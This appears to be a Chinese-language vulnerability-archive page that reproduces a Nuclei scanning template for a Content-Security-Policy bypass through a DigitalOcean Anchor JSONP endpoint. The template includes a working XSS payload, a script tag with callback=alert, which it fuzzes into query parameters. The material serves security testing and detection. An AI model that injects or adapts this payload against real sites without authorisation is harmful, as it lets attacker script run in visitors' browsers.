---
title: 'digitalocean-anchor-csp-bypass: Content-Security-Policy Bypass - DigitalOcean Anchor'
cve: ''
severity: 中危
type: ''
vendor: ''
product: DigitalOcean Anchor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/digitalocean-anchor-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/l_caLpeQHjsMwNppm8y-BdufXRNV4ELCtf-F99z_gigDNP_bifKRwTGzE9EQyJZSMxvIAjEgws1rA8PLG1WiOxMsMyxzUP31wKfVbNbl3Oc32UVefzZ9GG19cOkP7Qq-
references:
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/digitalocean-anchor-csp-bypass.yaml
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
---

# digitalocean-anchor-csp-bypass: Content-Security-Policy Bypass - DigitalOcean Anchor

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l_caLpeQHjsMwNppm8y-BdufXRNV4ELCtf-F99z_gigDNP_bifKRwTGzE9EQyJZSMxvIAjEgws1rA8PLG1WiOxMsMyxzUP31wKfVbNbl3Oc32UVefzZ9GG19cOkP7Qq-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DigitalOcean Anchor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: digitalocean-anchor-csp-bypass

info:
  name: Content-Security-Policy Bypass - DigitalOcean Anchor
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,digitalocean-anchor,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "digitalocean.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: digitalocean_anchor_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://anchor.digitalocean.com/index.php/form/getForm?munchkinId=113-DTN-266&form=1402&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "digitalocean_anchor_csp_xss == true"
# digest: 4b0a0048304602210095767d0651a872d3f7e3d9a1d9acf1caa524a8b3c1c32296fb286c9d6b648b06022100a73e1d25b5d8bfd461ecb2a4d56263919402b7adbf53d74b74d383aba9b4f82e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_digitalocean-anchor-csp-bypass-content-security-policy-bypass-digitalocean-anchor.yaml`](../../pocs/2025/2025_digitalocean-anchor-csp-bypass-content-security-policy-bypass-digitalocean-anchor.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/digitalocean-anchor-csp-bypass.yaml
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
